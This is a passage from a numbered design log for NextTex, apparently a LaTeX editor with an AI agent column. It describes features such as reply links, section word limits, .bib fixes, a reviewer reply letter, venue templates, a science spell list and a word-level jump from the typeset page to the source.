word, so "Figure 1" stood on two lines and a path broke at each hyphen.
A cell of forty characters or fewer, or one with no space in it, keeps
its line and the box scrolls; a longer cell with spaces is a sentence,
and wraps no narrower than 12 rem. The style guide carries the rule, and
the direction page's "Tables in the chat and the Markdown preview" draws
it.

While an answer streams in, the table arrives a line at a time. Until
its delimiter row is whole it reads as a paragraph and then becomes a
table; `same` compares a table's cells, so every table but the one still
growing is left alone by React, as the other blocks are. In the Markdown
preview each body row carries its source line, and a double-click on a
row goes to that row's line, as a list item does.

## 92. A link in a reply is a link

A backlog item since the tables went in: the column's Markdown knew
code, bold and italic inside a sentence, so a reply that pointed
somewhere showed its brackets and its address, and a README's links did
the same in the Markdown preview, which reads with the same parser. It
was left until where a link opens was decided. The typeset page had
not decided it: the preview draws no link layer, so a `\href` on the
page is blue and does nothing. The writer asked for the open backlog
items to be closed and left the design to me.

`inline` in `frontend/src/panes/prose.tsx` learns two spans. A Markdown
link, `[words](https://...)`, is its words, linked; its address may hold
one level of brackets, as a Wikipedia address does. A bare `http` or
`https` address is a link to itself, and gives back the full stop,
comma or closing bracket that ends the sentence around it. A code span
still wins, so an address in backticks stays code, and bold and italic
work beside a link as before.

Only `http`, `https` and `mailto` become links, through `linkable` in
the kit. What the agent writes comes partly from files other people
wrote, a `.bib`, a template, a pasted page, so a `javascript:` or
`data:` address in a reply must never be one click from running; it is
left as the literal text the model wrote, which is the honest failure
this renderer keeps to. `ExternalLink` checks again, so a caller that
forgot cannot make one.

A link opens in a new tab, with no opener and no referrer: the column
and the preview are things the writer is in the middle of, and the
browser's own status line shows the address before the click, so no
icon is added to say where it goes. It is drawn in the hint's ink and
not the pen's, since the pen means the agent and the style guide gives
the hint what is safe and interactive: an underline at 45 per cent of
the hint at rest, so a sentence with three links still reads as a
sentence, the whole hint at 1.5 px under the pointer, and the hint's
ring for the keyboard. On the preview's paper the hint is the light
theme's, as every ink there is. The two links the agent sheet carried
by hand in the pen's colour, the OpenAI keys page and the sign-in
address, are the kit's link now. The direction page's "Links in a
reply" draws it; `prose-inline.test.tsx` holds the parser and
`e2e/specs/reply-links.spec.ts` follows a link from a reply and from
the preview into a new tab, and finds the `javascript:` one as text.

## 93. Limits that stay in view

The first item of the roadmap run of 1 October 2026. Every venue has
limits and a writer checks them weekly while drafting, but the page
limit lived in *Before you submit*, which says so only when it is run,
and nothing knew a word limit at all.

A section, or the abstract, can carry a word limit, set once on its row
in the Sections drawer. A row with no limit offers *Limit* under the
pointer and on focus, a quiet inline button; pressing it, or pressing a
limit's count, turns the row's end into a small field followed by the
word "words", where Enter keeps the number, Escape leaves things as they
were, and an emptied field takes the limit away. A limited row ends with
"212 of 250" in the meta size and the third ink, and in the warning ink
at 500 once the section runs over. Nothing is counted for a row without
a limit, so an outline with none asks for nothing.

The abstract is a row of the outline now, at the level of the file's top
headings, since it is a place in the document and the one a limit most
often applies to. Its count runs from its `\begin` to its `\end`; a
section's runs from its heading to the next one at its level or above,
so its subsections count towards it. The count is texcount's, through
the route the strip's count uses, asked again after each build.

The row is a plain element holding two buttons, the heading's jump and
the limit's control, rather than a button around a button. The list
stays one tab stop: the limit's control on the row the arrows are on is
the next stop, and no other row's is.

When the project has a page limit, the strip under the source says
"7 of 8 pages" beside the word count, in the warning ink when over,
from the last build of the whole document, since a fast build's page
count is its chapter's. The limit is the one *Before you submit* sets,
and the segment drops before the word count on a narrow pane. Limits
are kept with the project in `nexttex.toml`, so a co-author's install
shows the same ones; a change to them alone does not mark the page out
of date. The direction page's "Limits that stay in view" draws it, and
`e2e/specs/limits.spec.ts` sets, counts, keeps and takes away a limit
and reads the strip within and over a page limit.

## 94. Copy path, on a file tree row

Asked for by the writer during the roadmap run: a file's place on disk
was nowhere to be had in the app, so taking it to a terminal or another
editor meant typing its path. A row's menu, the one its button and a
right-click open, gains *Copy path* after *Move to…*, with the other
items about the file's name and place, on a file and on a folder. It
copies the absolute path on the machine running NextTex, the project's
folder as the open payload gives it joined with the row's path, in that
folder's own separator, so a Windows install gives a Windows path
(`absolutePath` in `frontend/src/copy-path.ts`). It is quiet when it
works, as every Copy in the app is, and says so in a notice when the
browser refuses the clipboard; an install reached over plain http has
no Clipboard API, so `copyText` falls back to the older way. The
direction page draws it under the roadmap run, and
`e2e/specs/tree-menu.spec.ts` copies a file's path and a folder's and
reads the clipboard.

## 95. One-click fixes on the `.bib` rows

The second item of the roadmap run. A `.bib` file's rows said what was
wrong and left the repair to the writer, and the commonest repairs are
mechanical, so a row whose repair has one right answer carries it as a
verb named for what it does: *Protect capitals* on a title whose words
have a capital after their first letter, which most styles would lower;
*Drop them* on one row per file, taking out every `abstract` and every
`url` that sits beside a DOI; *Rename to lee2019* on a key that is not a
surname and a year where at least half the file's keys are, so a file
with its own convention is left alone; and *Merge* on the existing row
for two entries with one DOI, keeping the one with more filled fields,
the first on a tie, and pointing every `\cite` of the other at it.

The verb sits on a line of its own under the message, there at rest,
since it is what the row is for. It was drawn first beside Fix and Copy
at the row's end, and the render showed why not: those two are hidden
until the pointer arrives but keep their column's width, and a verb
like *Protect capitals* in that column squeezed every message in the
drawer to a word a line. Each repair rewrites only the entry it names,
never invents a value, and goes through the ordinary save, so it is a
version in History and is undone from there. The row leaves when the
file is checked again, which now happens whenever a change to the open
`.bib` arrives from anywhere but the writer's own typing. The direction
page's "One-click fixes on the .bib rows" draws it, and
`e2e/specs/bib-check.spec.ts` presses three of the verbs and watches
each row go.

## 96. Consistency checks that need no model

The third item of the roadmap run: what a copy editor sends back, found
by reading. Four checks, each the same question, whether two forms of
one thing coexist in the document: a compound written closed and open
or hyphenated, "dataset" beside "data set"; an abbreviation beside its
full form in front of a number or a reference, "Fig." beside "Figure",
outside a sentence's start, where many styles want the word in full; one
word in American spelling here and British there, each word its own
question, so British spelling with -ize is not a mix; and an acronym
defined as the long form with it in brackets and never used again, or,
where the document defines most of its acronyms, one used and never
defined. A document written throughout in one form gets nothing, which
is what keeps these apart from the grammar rules section 74 turned off
as matters of style.

Only the less common form is marked, with how often the other is used,
"\"Equation\" here, \"Eq.\" 15 times elsewhere mid-sentence". A first
version marked both forms and every undefined acronym; run over four of
the writer's own papers it found 111 rows in one, most of them the
writer's convention or the names of methods and programs. As built it
finds between one and six in each, every one a real mix. The rows sit
in the Build drawer among chktex's, and each reads the whole project's
prose, so the other form can be in another chapter: under the message,
the other form's first place, `chapters/two.tex:14`, is a quiet button
in the code face that goes there. The tie before `\cite` the roadmap
listed is chktex's warning 2 already. The direction page's
"Consistency checks that need no model" draws it, and
`e2e/specs/consistency.spec.ts` follows a row to the other form.

## 97. A figures and tables list

The fourth item of the roadmap run. A thesis has sixty figures, and the
questions about them are weekly: which is Figure 4.3, which one is never
mentioned, which was pasted from a screen. The Sections drawer now holds
two lists under one switch at its top, *Sections* and *Figures*, the
kit's segmented control on the drawer's tone, rather than a thirteenth
button on the bar, since both are the document's structure; the choice
is remembered on this computer.

*Figures* lists every figure and table the document reaches, in the
order a reader meets them, through every `\input` and `\include`. A row
says "Figure 3" in the ink and its page in the third ink, from the last
build, with the start of its caption on a second line, and at its end
how often the text refers to it: "1 ref", "3 refs", or "not referenced"
in the warning ink, which is the row a writer most wants to find. A
picture drawn under 150 ppi starts its caption line with its resolution
in the warning ink. Before a build, or for a figure with no label, the
row says "Figure" with no number. A press opens the source at it. The
direction page's "A figures and tables list" draws it, and
`e2e/specs/figures.spec.ts` finds an unreferenced table, follows it to
its source, and finds the choice remembered after a reload.

## 98. Typeset changes against a History version

The fifth item of the roadmap run. A revision goes back with a PDF that
marks what changed since the submitted version; the Git drawer has made
one since a commit, and many writers here never commit. Any version in
History now gives the same PDF, the document now against the project as
it stood at that version's moment, every file at its newest version
then and a chapter made since marked as added. Every version's menu,
which a right-click opens, gains *Changes as PDF* after Compare and
Name it. A named version, "submitted v1", offers it under the pointer
too, in Rename's place: it was drawn beside Rename, and the render at
the drawer's narrowest showed the row could not hold both, the time
wrapping under them, so Rename is in the menu there and the time keeps
one line. It builds while the button says Building and opens in a tab
of its own, as the Git drawer's does; without latexdiff neither is
offered. The direction page's "Typeset changes against a History
version" draws it, and `e2e/specs/history-changes.spec.ts` names a
version and opens its marked-up PDF.

## 99. Retraction and published-version check

The sixth item of the roadmap run. A cited paper since retracted is the
one reference a reviewer will certainly notice, and a cited preprint
since published should be cited as the journal's; both answers are in
the publisher's own record, where NextTex takes every reference from.
Before you submit offers, under what it read, *Ask the publishers'
records*, with a line saying it asks Crossref about the document's DOIs,
counted, and sends nothing else. It is the drawer's first question to
the network, so it runs only when pressed, never on a build, and its
answers are kept for a day. A retracted paper is a row in the error ink
under *Retracted*; the notice was drawn in the row and left to the
publisher's page once the render showed the message too long to read
at the drawer's narrowest; a preprint with a
journal version is a row under *Published since* naming the journal's
DOI; both groups head the list. After asking, the line says how many
DOIs were asked about and how many Crossref does not hold, an arXiv DOI
being DataCite's, so nothing is said about those; one the network did
not answer is counted and *Ask again* offered. A row goes to the entry
in the `.bib`. The direction page's "Retraction and published-version
check" draws it, and `e2e/specs/submit.spec.ts` asks, with the answers
a stand-in, and reads the rows and the line.

## 100. A submission source bundle

The seventh item of the roadmap run, at the step writers dread: a
journal's or a preprint server's source upload wants the files the
document uses and nothing else, the `.bbl` beside the main file, no
build folder, no drafts of figures, and, by preference, no comments a
referee could read. Each document's chips in the Download drawer end
with *source*, a `.zip` of exactly that: every `.tex` it reads, its
bibliographies and figures, the project's own packages, classes and
styles it loads, and the `.bbl` from its last build, paths as they are.
One check box under the documents, *Strip comments from the source*,
kept on this computer, takes them out on the way, leaving verbatim as it
is. A document not built yet has its source chip waiting, outlined, as
its PDF chip is, since the `.bbl` comes from the build. The direction
page's "A submission source bundle" draws it; `tests/test_bundle.py`
builds an extracted bundle on its own where TeX is installed, and
`e2e/specs/download.spec.ts` downloads one and reads what is in it.

## 101. Reply to reviewers

The eighth item of the roadmap run. A revision answers a list of
points, and the points are usually the comments left on the text. The
Comments drawer's foot holds *Write the reply letter* while any thread
is open. It writes `reply.tex` from a new template, *A reply to
reviewers*, also in New project's Start from, which wraps at six: one
`\point` per open thread, the thread's first message as the point, the
words it is about as `\quoted`, where they are as
`\source{chapters/two.tex:14}`, an empty `reply` to answer in, and the
rest of the thread as comments under it. A Ctrl-click on a `\source`
opens that line, and resting on it says the file and line, as an
`\input` does. A letter that exists is never rewritten: a second press
adds the points of threads opened since, under a dated comment, and
every answer already typed stays. The letter opens once written. The
template's own text says to send it with the marked-up PDF History
gives. The direction page's "Reply to reviewers" draws it, and
`e2e/specs/reply.spec.ts` comments on a sentence, writes the letter and
follows its point back.


## 102. A fold moves once and stops

The writer said on 1 October 2026 that folding and unfolding a pane
still did not feel smooth, and asked for it to be diagnosed and
improved. Filmed frame by frame and measured in the browser, the slide
itself was cheap, a millisecond or two of layout a frame. What showed
was at its two ends. The strip a folded pane leaves arrived only once
the slide had finished, so the neighbour grew 28 px past where it
settled and snapped back, and the page fitted to its width snapped with
it; on the way back the strip went in the first frame and the neighbour
jumped 28 px before anything moved. And the page, stretched to follow
the width, stayed soft for about 300 ms after the slide before pdf.js
drew it sharp, on a timer that under load fired inside the slide
instead.

The strip's place is now part of the move: it widens from nothing to
28 px over the frames the pane slides off in, and narrows back over the
frames it slides in, so the neighbour's width moves one way and stops.
The page is drawn for its new width in the frame after the last pane
comes to rest. Nothing on the direction page changes, since it draws
the slide and not the snap; its Motion section records the fix, as it
did the slide that was cut short under load. `e2e/specs/motion.spec.ts`
now reads the neighbour's width in the frames after the pane is hidden,
where the snap was, and checks that the page is not redrawn during the
slide.

## 103. Peeking at a drawer

The writer asked on 1 October 2026 for the bar to work two ways:
resting the pointer on a button opens that drawer over whatever panes
are open, in whatever arrangement, and a click contracts the panes and
docks the drawer, as before. They asked to see it drawn first, and the
direction page's "Peeking at a drawer" was approved after one fix to the
drawing, a column it had left blank beside the bar.

The peek is the overlay the drawer already is below 1100 px: the docked
width, under the band, on the float shadow, with no scrim, sliding out
from under the bar. It opens once the pointer has rested on a button for
200 ms, so a sweep down the bar to Settings opens nothing, and along the
bar it changes at once. It goes 300 ms after the pointer has left both
the button and the peek, the hover cards' time, and at once on Escape or
a press outside. Once it has been pressed, to open a file or to type a
query, it stays until one of those. Hovering the docked drawer's own
button does nothing; another button peeks over the docked one from the
same edge. A click docks the peeked drawer, the peek standing over the
column until the column is open under it. Touch and keyboard focus never
peek. Building it showed one thing the drawing had not: History takes
the keyboard as it mounts, so a peek at it took the caret out of the
source and, holding focus, kept itself open; focus a peeked drawer takes
for itself now goes back where it was. `e2e/specs/peek.spec.ts` holds
each case, `touch.spec.ts` the tap, and the contrast sweep measures the
peek over the source.

## 104. A faster peek, under the bar, and a Sections list that starts at its edge

The writer used the peek on 2 October 2026 and found four things. It
flew in over the icon bar; it would not go after a folder had been
opened in it to look at a figure's card; it took long to come and go;
and the Sections drawer, in their methylamine chapter, stood every
heading two steps in, with a table's `\input` sitting at the left edge
as though the heading after it were its child.

The bar is now lifted over the peek, so the peek slides out from under
it and the icons are never covered. It opens after 120 ms of rest, slides
in on `--dur-arrive` and back on `--dur-quick`, and goes 150 ms after the
pointer leaves. Over a docked drawer it is there at once and gone at
once, since that drawer is already out; the writer weighed allowing a
peek only while the drawer was folded and settled on this instead. Only
a field holding the keyboard keeps it open now, where any press did.
And the docked tree and a peek at Files share one set of open folders,
since each had kept its own and the peek showed every folder shut.

The outline's included file had the chapter's level whatever the file
around it held, so in a file of subsections the `\input` of a table set
the drawer's left edge. An included file now takes the level below the
heading it follows, or the shallowest heading's before any, and a file
of inputs alone keeps them where they were. Every drawer was rendered
docked and peeked in both themes after the change and looked right.
`e2e/specs/peek.spec.ts` holds the peek's cases, `outline.test.ts` the
nesting.

## 105. The Claude column peeks from the edge, and no agent means none

The writer asked on 2 October 2026 for the agent's column to peek as the
drawers do: in whatever view, the pointer pushed past the window's right
edge, past any scrollbar there, brings the column in over the panes, and
it docks only from its shortcut, its button or its strip. It peeks while
it is folded to its strip or parked off the edge on a narrower window,
after 120 ms within the last 3 px, at the drawer peek's pace; a pointer
near the edge but not at it, or one dragging to it, brings nothing.
Building it showed that a panel sliding in under a still pointer is not
entered until the pointer moves again, so a pointer taken straight off
left no leave and the peek stayed; whether the pointer is over it is now
read from the pointer's position while it shows. The writer also asked
that the column's slides match the drawer's; measured, both run on the
same tokens at every frame, and the peek uses the drawer peek's.

They asked too that with No agent chosen nothing about the agent works
or shows. The column, its strip, its button and its shortcut already
stood down; the selection's verb row still offered Reword, Shorten,
Expand and Ask, a build error still offered Fix, and the palette still
offered the agent. Each is gone without an agent now, and the selection
offers Comment alone. `e2e/specs/no-agent.spec.ts` checks every one.

## 106. The whole document's outline, beside the file's

The writer asked on 2 October 2026 for a third list in the Sections
drawer, *Typeset*: the complete outline of the document in the preview,
so that the source and the typeset page are both a press away, noting
that it is the more complete the more the document is split into chapter
files, which Sections, being the file in the editor, sees one at a time.
Drawn on the direction page and built as drawn but for one thing: the
drawing named each heading's file after its title, and the render showed
the names taking the titles' room at the drawer's width, so the file is
in the row's tooltip.

Typeset walks the previewed document from its own file through every
input in the reader's order, as the Figures list does, and pairs its
headings with the contents lines of the last build for their numbers and
pages. Those lines are read from the `.aux` files, where every build
writes them, since LaTeX writes a `.toc` only for a document that sets
its own table of contents, which the first build of this list missed. A
row is the number in the third ink, the title, and the page, which gives
way to *Source* under the pointer. A press shows the place on the page,
unfolding the preview if it was folded; before a build there is no page,
and a press opens the source. `e2e/specs/typeset.spec.ts` lists a
chapter file's headings after main.tex's, presses one to its page, and
opens another in the editor.


## 107. Venue templates, and a browser to choose them in

The last item of the roadmap, built on 2 October 2026. A writer starting
a paper looks first for the venue's template, and New project offered
six, as a row of buttons that had already wrapped. There are now
eighteen, and eleven guides to venues NextTex cannot ship, which a row
of buttons cannot hold.

**What ships, and why only that.** The licences were read first. Every
publisher class worth starting from is in TeX Live under the LPPL or CC
BY: ACM's acmart, IEEEtran, Springer's llncs, elsarticle and Elsevier's
CAS classes, the AMS's amsart, REVTeX, Oxford's authoring template,
memoir, moderncv and the metropolis theme. So NextTex ships only a
skeleton of its own for each, in its own words with no publisher's
sample text, and the class comes from TeX Live. The twelve new ones are
an ACM paper, an IEEE conference paper and an IEEE journal article,
Springer LNCS, an Elsevier article and an Elsevier CAS article, an AMS
article, a REVTeX article, an Oxford journal article, a thesis in
chapters, a CV and a metropolis talk. The conference kits that change
every year, NeurIPS, ICML, ICLR, ACL, CVPR and AAAI, carry no licence at
all, and Springer Nature, PLOS, Wiley, Taylor & Francis and MDPI hand out
zips whose terms say nothing about passing them on. Those are guides: the
browser lists each one with two or three steps and a link to the
publisher's own page.

**The form.** Start from is one block now, the chosen template's title
over its venue, with Change at its end. A template whose class this TeX
does not have says so under the block, naming the packages, and the
create button names both verbs, *Install acmart and create*. The project
is made, the template written, and then each package installed through
the Build drawer's own install, so the build that follows is a build of
the venue's document and the project opens on its page. A package that
will not install is said inside the project, which still opens.

**The browser.** Change turns the sheet into a field over chips over a
list: every word typed must appear in a template's title, venue, class
or summary, the projects filter's rule, and the chips, one per kind,
narrow the list to the kinds pressed. The groups come in one order, the
everyday kinds first, *Articles and reports*, *Talks*, *Letters and CVs*,
then *Conferences*, *Journals* and *Theses*, so the six templates most
projects start from are the top of the list. A row is two lines, the
title over the venue and the class, with a check in a column of its own
on the chosen one and *Installs acmart* at its end when the TeX lacks
it. One press chooses and goes back to the form; Enter in the field
chooses the first match. Escape clears the field, then goes back, and
never closes the sheet, which would lose the name and folder already
typed. A guide's row has no choice to make: *How to get it* opens its
steps under it with *Open the official page*.

The direction page's "The template browser" draws it, redrawn after the
first render where the drawing and the build differed: the chips are
named for the kinds rather than an *Everyday* chip, and the guide's link
takes the kit's hint colour. `e2e/specs/template-browser.spec.ts`
searches, narrows, opens a guide, audits the sheet with axe in both
themes, and makes an ACM project on a TeX that lacks acmart, with
`tests/fake_tlmgr.py` and `tests/fake_kpsewhich.py` standing in for the
TeX.

**Kept honest once per y bump.** Each template's manifest records the
version of its class it was last built against. The release workflow,
for a tag whose z is 0, runs `scripts/check_templates.py`, which asks
CTAN for each class's current version and each guide's page whether it
still answers, and writes what moved into the run's summary. It never
fails the release: a class that moved is a skeleton to build again, not
a fault in the push.

## 108. A card put away stays away while the writer works

Raised by the writer on 6 October 2026: a table's hover card closed with
Escape came back "every time I use the mouse to navigate to a point on
the table's source", which was a nuisance while editing a table. They
suggested a timeout before it shows again, or a card only on the
`\begin{tabular}` line, and left the choice open.

**Why neither as proposed.** A fixed timeout brings the card back in the
middle of the edit it was put away for. A card on the opening line alone
takes away the cell hover the writer asked for during the visual
overhaul, where resting on any row shows the table. The trouble was
narrower than either: the card had no memory of being put away, and a
click in the text did not cancel the rest that came before it, so a card
could arm after the click and land beside the caret just placed.

**Quiet, until the pointer leaves.** Escape on an open card, or a press
in the text, quiets the thing it was on. No card arms anywhere inside
it, so a formula in a quieted table's cell stays quiet too. The quiet
ends once the pointer has been off the thing for 1.5 s, which is the
timeout the writer asked for, counted from leaving rather than from the
key. Typing in the thing keeps it quiet, since the range follows the
edit. A drag with the button held arms nothing. The rule lives in
`hover-card.ts`, so every card has it: maths, tables, figures,
references, citations and files.

`table-hover.spec.ts` puts a table's card away with Escape, rests on
other cells, a formula in one and a cell after typing in it, and sees
no card; then leaves the table for two seconds and sees it come back. A
second test clicks a cell and rests on another, then drags across the
table, and sees no card either time.

## 109. Any text file opens in the editor

Raised by the writer on 7 October 2026: anything that can be opened as
text should open in the source editor. That means source files in common
languages, the input and output files of quantum chemistry and dynamics
programs, and `.xyz` files.

**What was wrong.** The editor opened a file only when its suffix was on
a list of eighteen. A Gaussian `.gjf`, an ORCA `.out`, a molecule's
`.xyz` and a Fortran `.f90` were each offered as a download, though each
is plain text.

**The bytes decide.** The server reads the first 8 kB of any file whose
name it does not know. A NUL byte, or bytes that are not UTF-8, make it
a binary; anything else is text and opens. The name still answers where
it is certain: pictures, archives, office files and checkpoints such as
`.chk` and `.gbw` are never read. `.dat` left the trusted list, because
it is as often a program's unformatted binary as a column of numbers.

**Code is drawn as code.** Every text file that is not prose skips the
spell checker. Prose here means LaTeX, BibTeX, Markdown, `.txt` and a name
with no extension. These files used to get LaTeX's mode, which drew
`%mem=4GB` as a comment and every `$` as maths. Now a source file is drawn
in its own language, with the same near-monochrome look and colour switch
as a Python script. About forty extensions have a language, including
Fortran, C and C++, shell and job scripts, Julia, R, MATLAB, JSON, YAML
and TOML. Each language is fetched the first time a file of it opens,
because the editor is in the first paint and its budget has no room for
modes nobody may open. A program's input or output has no language and
is plain text, which is what it is.

**Large outputs.** A text file over 2 MB has no shared document. The
editor used to bind to it anyway and showed an empty page marked
offline, which kept nothing typed into it. It now opens for reading,
with a notice saying so and naming the limit. Past 10 MB, which the file
route does not hand over, the file view offers a download and says the
file is too large to open here.

`e2e/specs/any-text.spec.ts` opens an `.xyz`, a `.gjf` and an `.f90`,
types into the last and sees it reach disk. It sees a binary under an
unknown suffix offered as a download, a 3 MB output open read-only, and
a 12 MB one shown as too large.

## 110. A file's history downloads as an audit trail

Raised by the writer on 7 October 2026: the edit history of a file should
be downloadable as an audit trail. They chose where it lives, asked for a
switch that stops the history thinning, and asked for thinning to stay the
default. Drawn on the direction page under "A file's history as an audit
trail" before it was built.

**Two ways in.** A file row's menu has **Download history** right after
History, in the group about the file's past. The History drawer's heading
row has the download icon beside its close chevron while it shows one
file; its tooltip says "Download this file's history as a ZIP". Both go
through `download` in `chrome.tsx`, never a link.

**What arrives.** One ZIP, built when asked and never kept. It holds every
stored version as its own file, oldest first; a log as CSV and JSON
naming who made each version, when, what kind of change it was and why;
a `SHA256SUMS` file that `sha256sum -c` checks without NextTex; and a
report to read in a browser, with the change from each version to the
next. The log says "this install" or the writer's display name where the
drawer says "you", since "you" means nothing to whoever reads the trail
later. A collaborator's version whose contents never reached this machine
is still a row, marked as not here.

**Keep every version.** A project switch, off by default, at the History
drawer's foot and on the settings sheet's This project group. Under it,
in the second ink, one sentence: off, how old versions thin; on, that a
burst of typing within 90 seconds is still one version and that history
grows faster. The foot uses the row People draws for Keep on my host,
under a second class name, `nx-drawer-switch`.

`e2e/specs/history-export.spec.ts` downloads the trail from the drawer
and from the file's menu and reads the archive's names, and turns the
switch on in the drawer and off on the settings sheet.


## 111. Science terms in the spell checker

Raised by the writer on 7 October 2026: the spell checker should know the
words of STEM writing, chemistry, mathematics, physics and biology, if it
could without slowing the app or swelling the install. Drawn on the
direction page under "Science terms in the spell checker" before it was
built.

**The problem was the list, not the checker.** The English list is SCOWL's
everyday size, 73,604 words, and it missed 57 of 80 common terms from the
four fields: "eigenvector", "enthalpy", "aldehyde", "mitochondria",
"fermion", "dataset". A page of results was a page of dotted lines under
correct words, the state §8's note on spell checking says a checker gets
switched off in.

**Two sources, each with one job.** SCOWL's largest lists, the same
author and licence as the everyday one, vouch that a spelling is real;
they hold half a million words, most of them no use to a writer here. A
count of how many of 3.4 million arXiv and PubMed abstracts use each word
says which of those papers use, and adds the few modern words SCOWL lacks,
"proteome" and "hyperparameter", when enough abstracts use them. Only the
words are kept; no abstract's text is. `scripts/make-wordlist.py` says how
they were chosen.

**Guards, because a corpus holds typos too.** A first reading of the
counts let in names, acronyms, the halves of accented names cut by the
tokeniser, and Spanish. Five guards came out of reading samples by hand:
a word written with a capital inside it is an acronym or a formula; a word
written in lower case by under half its documents is a name, kept only if
it is very common, which keeps Lyapunov and leaves Kowalski; a spelling
one edit from one twenty times as common is its typo, unless the two are
one word's forms; the tail of a far commoner word is a hyphen's leftover;
and a short list of known misspellings. 136 common misspellings, none of
them on that list, are all still underlined.

**The result.** 24,801 words, 160 kB on disk and 63 kB after brotli. They
travel in the English list's own chunk, so nothing is fetched while
spelling is off, and building the set costs about 15 ms more, once per
page. They accept 99.8 % of a 403-word sample from the six fields where
the everyday list accepts 34 %, and 93 % of 132 rarer terms the selection
was never tuned against, where it accepts 5 %. A smaller list, 45 kB,
cost seven points on the rarer terms to save 18 kB, so it was not taken.

**On by default, with one switch.** Science terms sits under Variety on
While you write, an Off and On control like the two above it, per
computer like them, on until the writer turns it off. Its note says what
it covers and that it is English only, since German, French, Spanish and
Portuguese are checked against Hunspell's own lists (§71). It follows
Variety: a British document accepts "ionisation" and not "ionization", as
it accepts "colour" and not "color". The command palette has "Science
terms: on" and "off".

`frontend/src/dictionary/words.test.ts` holds each field's terms, the two
spellings, and the misspellings; `e2e/specs/spelling.spec.ts` types a
sentence of terms with a typo in it, sees only the typo marked, turns the
switch off and sees every term marked, and after a reload still.


## 112. A double-click on the page selects its word

The writer found the jump from the typeset page to the source unreliable:
the caret often went to the start of the paragraph, or to the same word
somewhere else in it, and maths, a coloured phrase and a heading were the
worst. They asked for every way it breaks to be found first, then fixed,
and for the word to be selected in the source rather than the caret put
in front of it, so it is easy to spot.

**The census.** `bench/inverse-search/` compiles two stress documents and
clicks every word on their pages the way the preview does, through pdf.js
for the text layer and the `synctex` binary for the line, then again after
5, 50 and 500 lines are added above and 2 deleted; the same pass runs in
Chromium through the app. Of 528 words in Chromium, 333 landed right. The
rest fell into these causes, largest first:

- **A word used twice in a paragraph** landed on its first use. A writer's
  paragraph is one line, and the search took the first match on the line.
- **A single letter, a number, anything in maths** was never searched
  for, so the caret went to the line's start, which is the paragraph's.
  `$S_0$` is set as an "S" and a "0", and Chromium's double-click selects
  nothing on a one-letter span.
- **A word inside a command**: "red" in `\textcolor{red}`, "section" in
  `\section`, "left" in `\left(`.
- **The heading guess misfired**: a numbered list item counted as a
  heading, and a paragraph's words were sent to the heading line.
- **An accent set as a glyph of its own**, `Schr\"odinger`, reads
  "Schr¨odinger" on the page in two pieces, and a word hyphenated at a
  line end is two words there.
- **Text TeX made up**, a section number, "Figure 1", a footnote mark,
  went to the line's start.
- **Writing since the build**: with 50 lines added above, 337 of about 510
  clicks found nothing, since the search looked forty lines away.

**What it does now.** The word and 120 characters of the page either side
are read from the text layer, not from the browser's selection. Both they
and the source are reduced to the letters and digits TeX sets, the source
without its commands, keys, comments, colour names and column
specifications, its accent macros and Greek turned into letters, with a
map back to the columns. Every place the word's letters occur near the
line synctex named is scored by how far the two texts agree outwards from
it, and the best one is selected. A word with no letters in the source
selects the command between its neighbours: `\section` for its number,
`\caption` for "Figure", `\item` for a list's label, `\cite` for "[3]",
`\begin{theorem}` for "Theorem 2". A number at the very end of a page is
its page number and moves nothing. The line synctex named is first carried
through what was written since the build the page came from, by keeping
each open file's text from the moment that build started. On the same
stress document 447 of the same words land on the word that was clicked;
what remains is the census's own ground truth being wrong where a footnote
or a float reorders the page, and a display equation's superscripts.

**What the writer sees.** The word is selected and the editor has the
keyboard, so typing replaces it. For the 700 ms the line flash took it
wears the page's own SyncTeX mark, the pen's wash inside a 1 px pen
outline, then fades over 450 ms to the selection alone; no line flashes.
Rendered beside its drawing, the selection was the faintest thing on its
line: the editor marks every other copy of a selected word, and a
paragraph that uses the word four times showed three loud copies around
one quiet one, with the Comment row over it. So the other copies are not
marked, and the row does not come, until the writer changes the selection
or the text. A jump that finds nothing does what it did: the caret at the
line's start and the line flashed. The Markdown preview's double-click
does the same, with its block's text as the context.

`locate-word.test.ts`, `pdf-click.test.ts` and `build-lines.test.ts` hold
a case for every cause above; `e2e/specs/inverse-word.spec.ts` double-
clicks a repeated word, `S_0`, a colour's name, a heading, a table cell, a
caption and an accented word in Chromium and checks what is selected and
where, and adds sixty lines above a paragraph with compiling off before
clicking the page built without them.


## 113. The page's text, selected and copied

Raised by the writer while §112 was being built: refine the text layer
over the typeset page wherever there is room, in how it looks, what it
does or what it costs. An audit drove it in Chromium over the stress
document and found three things; the selection's look, the hint's wash
at 42 %, was checked over text, maths and a figure in both themes and
kept.

**A drag no longer drops what it selected.** Dragging down a paragraph
selected 146, 304, then 561 characters, and the moment the pointer
reached the gap under the paragraph the selection fell to 15. The page's
spans are transparent boxes over the glyphs with nothing between them,
so over a gap the browser put the selection's end wherever the gap's
nearest node was. pdf.js's own viewer guards this with an element at the
end of each layer that, while a drag is under way, lies under the spans
and moves beside the selection's moving end; NextTex's stylesheet had the
rule for it and nothing ever made the element. It is made now, and the
same drag grows 561, 561, 749.

**A copy reads as the page does.** A font with no accented letters sets
the accent as a glyph of its own before the letter, so a copy of
"Schrödinger" carried "Schr¨odinger", "café" carried "caf´e", "naïve"
carried "na¨ıve", and a word TeX hyphenated carried "misrep-", a line
break and "resentations". The copy puts each accent on its letter and
joins a hyphenated word when the next line goes on in lower case, which
is how TeX's hyphenation looks; a capital after the break keeps the
hyphen, and every other line break is kept.

**A zoom rescales the text instead of rebuilding it.** Each step of a
zoom asked the worker for the text of every page in view and built every
span again, about 80 ms for a page before its text could be selected at
the new size. The layer is kept with the document it came from, and a new
size of the same document resizes the spans where they are, through
pdf.js's own `update`. Nothing on screen changes but how soon the text is
there.

`pdf-select.test.ts` holds the copy's cases; `e2e/specs/pdf-overlay.spec.ts`
drags from a paragraph into the gap under it and fails if the selection
ever shrinks, which it did on the first step into the gap before the
guard, copies accented and hyphenated words from the page, and zooms in and
finds the first span the same element, larger.

## 114. Markdown is drawn as Markdown

A failing browser run on 2 October 2026 caught a Markdown buffer's
`.cm-content` saying `data-language="stex"`. The tracker held it as a
question: was Markdown meant to share the TeX mode, or did it pick it up
by mistake? By mistake. `languageExtensions` handed LaTeX's mode to every
file the spell checker reads, and `PROSE` in `file-kinds.ts` counted a
`.md`, a `.txt` and a README among them, so a note got a comment after
every `%`, maths after every `$`, folding at a `\section`, the maths
hover, and completion offering LaTeX commands.

**Markdown has a mode of its own.** `markdownMode` reads what the
Markdown pane's parser reads: headings, fences and inline code, emphasis,
links, the markers of lists and quotes, rules and HTML comments. A
